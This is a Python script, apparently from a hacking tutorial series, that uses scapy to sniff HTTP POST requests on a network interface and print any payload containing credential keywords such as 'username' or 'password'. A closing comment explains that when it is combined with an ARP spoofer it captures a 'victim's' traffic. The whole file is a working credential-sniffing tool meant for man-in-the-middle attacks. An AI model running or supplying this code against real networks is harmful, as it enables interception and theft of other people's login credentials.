import scapy.all as scapy
from scapy.layers import http  # Required to parse the HTTP layer
import argparse  # To get the interface from the user
import os
import sys

def get_interface():
    parser = argparse.ArgumentParser()
    parser.add_argument("-i", "--interface", dest="interface",
                        help="Interface to sniff on (e.g., 'Wi-Fi', 'Ethernet', 'en0').")
    options = parser.parse_args()
    if not options.interface:
        parser.error("[-] Please specify an interface. Use --help for more info.")
    return options.interface

def sniff(interface):
    # store=False -> Do not keep packets in memory (for performance)
    # prn=process_sniffed_packet -> Call this function for every captured packet
    print(f"[+] Sniffing on interface: {interface}...")
    scapy.sniff(iface=interface, store=False, prn=process_sniffed_packet)

def get_login_info(packet):
    """
    Searches for keywords like 'username', 'password'
    inside the HTTP POST data (payload).
    """
    if packet.haslayer(scapy.Raw):
        # The 'Raw' layer carries the actual data payload
        # (e.g., "username=test&password=123")
        payload = packet[scapy.Raw].load

        # Convert payload to string for safer processing
        try:
            payload_str = payload.decode('utf-8')
        except UnicodeDecodeError:
            return None  # Skip non-UTF-8 data (e.g., images)

        keywords = ["username", "user", "login", "password", "pass", "pwd", "user_name", "creds"]

        # Check if this is a POST request (sending data)
        if packet.haslayer(http.HTTPRequest) and packet[http.HTTPRequest].Method == b'POST':
            # Is any of these keywords in the payload?
            for keyword in keywords:
                if keyword in payload_str.lower():
                    # If we find it, this is the "winning" moment.
                    # We can log this data or print it.
                    return payload_str
    return None

def process_sniffed_packet(packet):
    """
    The main callback function that processes every sniffed packet.
    """
    # Is the packet an HTTP packet? (HTTP runs on TCP)
    if packet.haslayer(http.HTTPRequest):
        # Get the 'Host' (e.g., testwebsite.com) and 'Path' (/login)
        try:
            url = (packet[http.HTTPRequest].Host + packet[http.HTTPRequest].Path).decode('utf-8')
            print(f"[+] HTTP Request >> http://{url}")
        except Exception:
            print("[+] HTTP Request >> (Could not decode URL)")

        # Search for potential login info in this packet
        login_info = get_login_info(packet)
        if login_info:
            print(f"\n\n[!!!] POTENTIAL CREDENTIALS FOUND [!!!]")
            print(f"    URL: http://{url}")
            print(f"    Payload (Data): {login_info}")
            print("="*50 + "\n")

if __name__ == "__main__":
    # Note: This script, on its own, only sees your *own* HTTP traffic.
    # When combined with ARP Spoofer, it sees the *victim's* traffic.
    
    # Check for admin rights
    if os.name != 'nt' and os.geteuid() != 0:
        print("[-] This script must be run as root (sudo).")
        sys.exit(1)
    elif os.name == 'nt':
         # Basic check for Windows. A real check is more complex.
         pass 

    # 1. Get the interface from the user
    interface_to_sniff = get_interface()

    # 2. Start sniffing
    try:
        sniff(interface_to_sniff)
    except KeyboardInterrupt:
        print("\n[+] Sniffing stopped by user. Exiting.")
    except Exception as e:
        print(f"[-] An error occurred: {e}")
        print("[-] Make sure you are running this script with Administrator/root privileges.")
        print("[-] Also ensure the specified interface name is correct.")